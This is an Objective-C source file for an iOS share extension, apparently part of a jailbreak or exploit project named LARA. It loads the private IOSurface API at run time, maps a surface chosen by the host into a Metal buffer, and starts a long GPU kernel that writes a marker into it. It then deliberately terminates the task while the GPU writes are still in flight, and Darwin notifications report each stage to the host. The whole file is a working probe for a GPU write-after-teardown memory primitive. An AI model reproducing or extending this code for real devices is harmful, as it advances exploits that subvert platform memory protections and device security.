// gpuappex: LARA GPU helper packaged as an app extension.
//
// Runs in its own process/task.  The host passes an IOSurface id in the share
// item text ("laragpu:<id>"); this process looks that surface up, wraps it in a
// Metal buffer, submits a long compute kernel that writes the marker into it,
// and exits.  The host owns the surface and reads it before and after, so the
// observation does not depend on freed pages being recycled.
//
// Built with -Wl,-e,_NSExtensionMain: the entry point is Foundation's
// NSExtensionMain, which instantiates NSExtensionPrincipalClass.

#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#import <UIKit/UIKit.h>
#include <unistd.h>
#include <dlfcn.h>
#include <string.h>

#define APPEX_MARKER  0x4750554154313301ULL   /* "GPUAT13" */
#define APPEX_THREADS (1u << 20)
#define APPEX_ITERS   200000u
#define APPEX_BYTES   ((size_t)APPEX_THREADS * sizeof(uint64_t))

#define APPEX_START    "com.roooot.lara.gpu.appex.start"
#define APPEX_SHARE    "com.roooot.lara.gpu.appex.share"
#define APPEX_SUBMIT   "com.roooot.lara.gpu.appex.submit"
#define APPEX_NOMAP    "com.roooot.lara.gpu.appex.nomap"
#define APPEX_NOLOOKUP "com.roooot.lara.gpu.appex.nomap.lookup"
#define APPEX_NOLOCK   "com.roooot.lara.gpu.appex.nomap.lock"
#define APPEX_NOBASE   "com.roooot.lara.gpu.appex.nomap.base"
#define APPEX_NODEV    "com.roooot.lara.gpu.appex.nomap.device"
#define APPEX_NOSUBMIT "com.roooot.lara.gpu.appex.nosubmit"
#define APPEX_NOTEXT   "com.roooot.lara.gpu.appex.notext"

static void appex_post(const char *name)
{
    NSString *n = [NSString stringWithUTF8String:name];
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         (__bridge CFStringRef)n, NULL, NULL, true);
}

static NSString *appex_source(void)
{
    return @"#include <metal_stdlib>\n"
            "using namespace metal;\n"
            "kernel void lara_spin(device ulong *out [[buffer(0)]],\n"
            "                      constant ulong &v [[buffer(1)]],\n"
            "                      constant uint &iters [[buffer(2)]],\n"
            "                      uint i [[thread_position_in_grid]]) {\n"
            "  ulong x = (ulong)i + 1u;\n"
            "  for (int phase = 0; phase < 2; phase++) {\n"
            "    for (uint k = 0; k < iters; k++) {\n"
            "      x = x * 6364136223846793005UL + 1442695040888963407UL;\n"
            "    }\n"
            "    out[i] = v;\n"
            "  }\n"
            "}\n";
}

/* Write the marker into the surface's pages through the GPU, then return
   without waiting: the point is for the kernel to still be running when this
   task goes away. */
static int appex_submit(id<MTLDevice> dev, void *base, size_t len)
{
    NSError *err = nil;
    id<MTLLibrary> lib;
    id<MTLFunction> fn;
    id<MTLComputePipelineState> pso;
    id<MTLCommandQueue> q;
    id<MTLBuffer> buf;
    id<MTLCommandBuffer> cb;
    id<MTLComputeCommandEncoder> enc;
    uint64_t marker = APPEX_MARKER;
    uint32_t iters = APPEX_ITERS;
    NSUInteger n, tg;

    lib = [dev newLibraryWithSource:appex_source() options:nil error:&err];
    fn = lib ? [lib newFunctionWithName:@"lara_spin"] : nil;
    pso = fn ? [dev newComputePipelineStateWithFunction:fn error:&err] : nil;
    q = [dev newCommandQueue];
    buf = base ? [dev newBufferWithBytesNoCopy:base
                                        length:len
                                       options:MTLResourceStorageModeShared
                                   deallocator:nil] : nil;
    if (!pso || !q || !buf) {
        NSLog(@"lara-appex: setup failed: %@", err);
        return -1;
    }

    cb = [q commandBuffer];
    enc = [cb computeCommandEncoder];
    if (!cb || !enc) return -1;
    [enc setComputePipelineState:pso];
    [enc setBuffer:buf offset:0 atIndex:0];
    [enc setBytes:&marker length:sizeof(marker) atIndex:1];
    [enc setBytes:&iters length:sizeof(iters) atIndex:2];
    n = len / sizeof(uint64_t);
    tg = pso.maxTotalThreadsPerThreadgroup;
    if (tg > 64) tg = 64;
    if (!tg) tg = 1;
    [enc dispatchThreads:MTLSizeMake(n, 1, 1) threadsPerThreadgroup:MTLSizeMake(tg, 1, 1)];
    [enc endEncoding];
    [cb commit];

    NSLog(@"lara-appex: submitted %lu threads x %u iters into surface", (unsigned long)n, iters);
    return 0;
}


/* IOSurface is private on iOS: no public header in the SDK, so bind it at
   run time.  The property keys are the framework's own CFString constants,
   which are content-equal to these. */
typedef uint32_t IOSurfaceID;
typedef struct __IOSurface *IOSurfaceRef;

static IOSurfaceRef (*g_surf_create)(CFDictionaryRef);
static IOSurfaceID  (*g_surf_id)(IOSurfaceRef);
static void        *(*g_surf_base)(IOSurfaceRef);
static int32_t     (*g_surf_lock)(IOSurfaceRef, uint32_t, uint32_t *);
static int32_t     (*g_surf_unlock)(IOSurfaceRef, uint32_t, uint32_t *);
static IOSurfaceRef (*g_surf_lookup)(IOSurfaceID);

static int surf_load(void)
{
    void *h = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW);
    if (!h) h = dlopen("/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface", RTLD_NOW);
    if (!h) return 0;
    g_surf_create = dlsym(h, "IOSurfaceCreate");
    g_surf_id     = dlsym(h, "IOSurfaceGetID");
    g_surf_base   = dlsym(h, "IOSurfaceGetBaseAddress");
    g_surf_lock   = dlsym(h, "IOSurfaceLock");
    g_surf_unlock = dlsym(h, "IOSurfaceUnlock");
    g_surf_lookup = dlsym(h, "IOSurfaceLookup");
    return g_surf_create && g_surf_id && g_surf_base && g_surf_lock && g_surf_unlock && g_surf_lookup;
}

@interface LaraGPUViewController : UIViewController <NSExtensionRequestHandling>
@end

@implementation LaraGPUViewController

- (void)viewDidLoad
{
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor blackColor];
}

- (void)finish:(NSExtensionContext *)context code:(int)code
{
    [context completeRequestReturningItems:@[] completionHandler:^(BOOL expired) {
        _exit(code);
    }];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{ _exit(code); });
}

- (void)beginRequestWithExtensionContext:(NSExtensionContext *)context
{
    NSExtensionItem *item;
    NSItemProvider *prov;

    appex_post(APPEX_START);

    item = context.inputItems.firstObject;
    prov = item.attachments.firstObject;
    if (!prov) {
        appex_post(APPEX_NOTEXT);
        [self finish:context code:2];
        return;
    }

    [prov loadItemForTypeIdentifier:@"public.plain-text"
                            options:nil
                  completionHandler:^(NSString *text, NSError *err) {
        IOSurfaceID sid = 0;
        IOSurfaceRef surf;
        id<MTLDevice> dev;
        void *base;
        int rc;

        if ([text isKindOfClass:[NSString class]] &&
            [text hasPrefix:@"laragpu:"]) {
            sid = (IOSurfaceID)strtoul([[text substringFromIndex:8] UTF8String], NULL, 10);
        }
        if (!sid) {
            appex_post(APPEX_NOTEXT);
            [self finish:context code:3];
            return;
        }

        if (!g_surf_create) {
            if (!surf_load()) { appex_post(APPEX_NOMAP); [self finish:context code:8]; return; }
        }
        surf = g_surf_lookup(sid);
        if (!surf) {
            NSLog(@"lara-appex: lookup %u failed", sid);
            appex_post(APPEX_NOLOOKUP);
            [self finish:context code:4];
            return;
        }
        if (g_surf_lock(surf, 0, NULL) != 0) {
            NSLog(@"lara-appex: lock %u failed", sid);
            appex_post(APPEX_NOLOCK);
            [self finish:context code:5];
            return;
        }
        base = g_surf_base(surf);
        if (!base) {
            NSLog(@"lara-appex: no base address for %u", sid);
            appex_post(APPEX_NOBASE);
            [self finish:context code:6];
            return;
        }
        dev = MTLCreateSystemDefaultDevice();
        if (!dev) {
            NSLog(@"lara-appex: no Metal device");
            appex_post(APPEX_NODEV);
            [self finish:context code:7];
            return;
        }

        appex_post(APPEX_SHARE);
        rc = appex_submit(dev, base, APPEX_BYTES);
        if (rc == 0) appex_post(APPEX_SUBMIT);
        else appex_post(APPEX_NOSUBMIT);
        /* Do not unlock: the task is about to disappear with the flush in
           flight, which is the whole point. */
        [self finish:context code:(rc == 0 ? 0 : 7)];
    }];
}

@end
